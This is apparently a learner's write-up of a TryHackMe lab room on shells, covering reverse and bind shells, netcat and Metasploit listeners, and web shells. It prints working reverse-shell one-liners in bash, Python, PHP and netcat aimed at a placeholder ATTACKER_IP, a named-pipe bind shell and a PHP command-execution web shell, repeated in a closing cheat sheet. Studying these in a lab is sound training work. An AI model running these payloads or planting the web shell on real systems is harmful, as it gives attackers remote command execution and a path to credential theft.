# TryHackMe: Shells Overview
> Room URL: https://tryhackme.com/room/shellsoverview
> Date completed: 2026‑12‑24
> Difficulty: Easy
> Category: Cyber Security 101 / Offensive‑Shell‑Reverse‑Bind‑Web‑Shell‑Netcat‑Payloads‑Listeners

## Room Goal
Fundamental shell‑concept room for offensive security. Learn core shell terminology, **reverse shells**, **bind shells**, shell listeners, common payload syntax across multiple languages, and web shells. Hands‑on deployable lab VM to practise getting different shell types and capture flags. Critical prerequisite for exploitation, post‑exploitation and CTF boot‑to‑root challenges.

## Prerequisites
- Basic Linux command‑line understanding
- Understand TCP/IP networking, ports
- Lab: AttackBox + deployable target VM (`MACHINE_IP`). Netcat pre‑installed on AttackBox.

## Tasks Breakdown (step‑by‑step room workflow)

### Task 1 — Room Introduction
- Room overview: When compromising systems, gaining a shell is a primary objective — interactive command‑line access to target machine. This room covers major shell categories, listeners, payload syntax, and hands‑on practical lab exercise.
- Learning Objectives:
  - Understand what a shell is and common post‑compromise activities
  - Differentiate reverse‑shell vs bind‑shell (connection direction difference)
  - Configure shell listeners (netcat and alternatives)
  - Recognise multi‑language reverse / bind shell payloads
  - Understand web shells for web‑app compromise scenarios
  - Complete hands‑on lab practising shell techniques, retrieve flags
- Deploy lab VM; mark task finished.

### Task 2 — Shell Overview
**Shell**: Command‑line interface that lets you interact with an operating system.
- Linux examples: `bash`, `sh`, `zsh`
- Windows examples: `cmd.exe`, `powershell.exe`

Key post‑shell‑access activities:
1. **Privilege Escalation**: Gain higher permissions from initial compromised user
2. **Pivoting**: Use compromised host as stepping‑stone to attack other internal network machines
3. Looting / data exfiltration: Collect sensitive files, credentials
4. Persistence: Create back‑doors to keep access after disconnect

> Two primary network‑shell types for penetration‑testing: **Reverse Shell** and **Bind Shell**.
- Answer concept knowledge‑check; mark task done.

### Task 3 — Reverse Shell
**Reverse Shell (Connect‑Back Shell)**:
> **Target machine initiates outgoing connection back to your attacker machine**. Attacker runs a listener waiting for incoming connection.

Why reverse shells are preferred in real‑world:
- Most firewalls block **incoming** connections to internal hosts, but permit **outgoing** connections to internet. Reverse‑shell abuses this firewall asymmetry.

Workflow:
1. **Attacker**: Start listener waiting for inbound connection.
2. **Target**: Execute reverse‑shell payload; target makes outbound TCP connection to attacker IP:port.
3. Once TCP connection established: Attacker gets interactive shell session on target.

Basic netcat listener (Attacker‑side):
```bash
nc -lvnp 4444
```
Flags breakdown:
- `-l`: Listen mode
- `-v`: Verbose output
- `-n`: No DNS resolution (faster, less noise)
- `-p`: Port number to listen on

Simple Linux netcat reverse‑shell payload (run on target):
```bash
nc ATTACKER_IP 4444 -e /bin/bash
```
> Limitation: Some netcat builds do **not** support `-e` execute flag; need alternative payload syntax.
- Understand reverse‑shell workflow; mark task complete.

### Task 4 — Bind Shell
**Bind Shell**: Opposite connection direction compared to reverse shell.
> Target machine opens / **binds a listening network port** on itself. Attacker connects *into* this open port from outside to obtain shell.

Workflow:
1. **Target**: Execute bind‑shell payload, start listening port on target host.
2. **Attacker**: Run netcat and connect to target IP + listening port.
3. After successful TCP connect: Attacker receives shell session.

Example Linux bind‑shell payload (target‑side, using named pipe workaround for netcat without `-e`):
```bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | bash -i 2>&1 | nc -l 0.0.0.0 4444 > /tmp/f
```
Attacker connects:
```bash
nc MACHINE_IP 4444
```

Bind‑shell downsides (why less common):
1. Firewalls often block **incoming** connections to target ports → will fail frequently.
2. New open listening port on target is highly suspicious for defenders / IDS.
3. Privileged ports (< 1024) require root privileges to bind.

> Important: Ports **below 1024 are privileged ports**, need root/sudo to bind‑listen.
- Answer bind‑shell lab‑questions; mark task finished.

### Task 5 — Shell Listeners
Listeners run **on attacker machine**, waiting for incoming reverse‑shell connections.

1. **Netcat (`nc`)**: Most common basic listener
```bash
nc -lvnp 4444
```
> Caveat: Default netcat shells are **non‑interactive**: no proper tty, no `Ctrl+C`, no tab‑completion. Need additional steps to stabilise shell.

2. **rlwrap**: Wrapper for netcat to give improved interactive shell (history, ctrl‑c, tab completion)
```bash
rlwrap nc -lvnp 4444
```

3. **Metasploit multi/handler**: Used for meterpreter / staged payloads (Metasploit framework)
```msf6
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST ATTACKER_IP
set LPORT 4444
run
```

> Practical note: Raw netcat reverse shells are unstable; post‑connection you can perform TTY upgrade for full interactivity.
- Review listener types; mark task done.

### Task 6 — Shell Payloads
Shell payload = piece of code / command executed **on target machine** to spawn reverse‑ or bind‑shell.
Multiple language examples (Bash, Python, PHP, Netcat, AWK etc).

Common Linux reverse‑shell payload snippets:
```bash
# Bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'

# PHP
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/bash -i <&3 >&3 2>&3");'
```

Key points:
- Different payloads work depending what interpreter/language is present on target host.
- Websites running PHP can execute PHP payloads if you achieve code‑execution vulnerability.
- Resources like `revshells.com` generate custom reverse‑shell payloads for many OS/language combinations.
- Answer payload‑related knowledge‑check; mark task complete.

### Task 7 — Web Shell
**Web‑shell**: Script (usually PHP / ASPX / JSP) uploaded to target web‑server. You interact with shell over HTTP / HTTPS protocol via web browser or curl.

Characteristics:
1. Traffic travels over normal web port (80/443); blends‑in with regular web traffic. Good for bypassing strict firewalls that block raw TCP ports.
2. **No need for incoming / outgoing raw TCP ports**: uses existing web service.
3. Limitations: Usually non‑interactive; commands sent via HTTP POST/GET parameters; depends on web‑server user permissions.

Simplified PHP web‑shell one‑liner example:
```php
<?php system($_REQUEST['cmd']); ?>
```
Usage: Browse to `http://target/shell.php?cmd=whoami`; web‑server executes `whoami` and returns output in HTTP response.

> Web‑shells are very common after file‑upload vulnerabilities on web‑applications.
- Understand web‑shell concept; mark task finished.

### Task 8 — Practical Task
Hands‑on lab VM exercise:
1. Perform reverse‑shell attack, capture flag 1.
2. Perform bind‑shell attack, capture flag 2.
3. Upload / leverage web‑shell to get flag 3.

Lab workflow notes:
- Start correct listener on AttackBox before executing reverse‑shell payload on target.
- For bind‑shell: run payload on VM, then connect netcat from AttackBox to target open port.
- Web‑shell part: leverage lab web‑service to execute commands and retrieve final flag.
> Collect all three flags and submit answers.
- Complete practical lab exercise; mark task done.

### Task 9 — Conclusion
Recap room topics:
- Shell = command‑line OS interface (bash, cmd, powershell). Post‑compromise actions: privilege escalation, pivoting, looting, persistence.
- **Reverse shell**: target connects back out to attacker listener; favoured for firewall bypass.
- **Bind shell**: target opens listening port; attacker connects inbound; less common due to firewall risk; ports < 1024 need root.
- Listeners: netcat, rlwrap, metasploit multi/handler. Raw netcat shells lack full TTY interactivity.
- Multi‑language shell payloads (bash, python, php etc); revshells.com for generating payload variants.
- **Web‑shell**: Script on web‑server, command execution over HTTP(S); traffic masquerades as normal web traffic.
- Practical lab practised reverse‑shell, bind‑shell and web‑shell scenarios to collect flags.
- Reading‑only conclusion task; mark finished.

## What I Learned
- Shell provides command‑line OS interaction; Linux (`bash/sh`), Windows (`cmd.exe` / `powershell`). After getting shell access attackers perform privilege escalation, pivoting, data‑looting, persistence.
- **Reverse shell**: target makes outbound connection back to attacker’s listener. Preferred technique because most firewalls block incoming connections but allow egress outbound traffic.
- **Bind shell**: target opens listening port; attacker connects into target. Less real‑world usage; privileged ports (< 1024) need root; open port creates obvious IDS indicator.
- Listeners: basic `nc‑lvnp`, `rlwrap` improves interactivity, Metasploit `multi/handler` for meterpreter payloads. Default netcat shells lack proper TTY.
- Wide variety of reverse‑shell payloads for bash, python3, php etc; payload compatibility depends on what languages exist on target machine. Tools like revshells.com generate tailored payloads.
- **Web‑shell**: uploaded script on web‑server, execute OS commands via HTTP requests over port 80/443. Advantage: traffic looks like normal web traffic; limitation: usually non‑interactive, permissions limited to web‑server process user.

## Challenges & Observations
> - Many netcat versions do **not** support `-e` flag for executing shells; must use alternative pipe‑based payload syntax.
> - Raw netcat reverse shells are not fully interactive; no Ctrl+C / tab completion, need TTY upgrade.
> - Bind shells often fail in real environments because firewalls block incoming connections to target host ports.
> - Web‑shell permissions are constrained to whatever user account the web‑server process runs under (often www‑data).
> - Always start your listener **before** launching reverse‑shell payload on target, otherwise connection has nowhere to land.

## Useful Notes
> Shells Overview Cheat‑Sheet
```bash
# Attacker — netcat basic listener (reverse‑shell)
nc -lvnp 4444

# Better interactive listener with rlwrap
rlwrap nc -lvnp 4444

# Linux netcat reverse‑shell (target side, with ‑e support)
nc ATTACKER_IP 4444 -e /bin/bash

# Bash reverse‑shell payload (target side)
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Python3 reverse‑shell payload (target side)
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'

# Bind‑shell target‑side (named‑pipe workaround)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | bash -i 2>&1 | nc -l 0.0.0.0 4444 > /tmp/f
# Attacker connect to bind‑shell
nc MACHINE_IP 4444
```
Simple PHP one‑liner web‑shell:
```php
<?php system($_REQUEST['cmd']); ?>
```
> Useful external resource: https://www.revshells.com — generate custom reverse‑shell payloads.

> Privileged ports reminder: Ports **below 1024 require root/sudo** to bind‑listen.

## Personal Takeaways
> Understanding shell types is absolutely foundational for penetration‑testing and CTFs. The difference between reverse‑shell and bind‑shell connection direction explains why reverse‑shells are overwhelmingly preferred against firewalled targets. Web‑shells are a special category working purely over HTTP; they shine when raw TCP ports are blocked. Remember raw netcat shells are unstable and often need TTY upgrade for full interactivity. Always start your listener before triggering reverse‑shell payload on target machine.
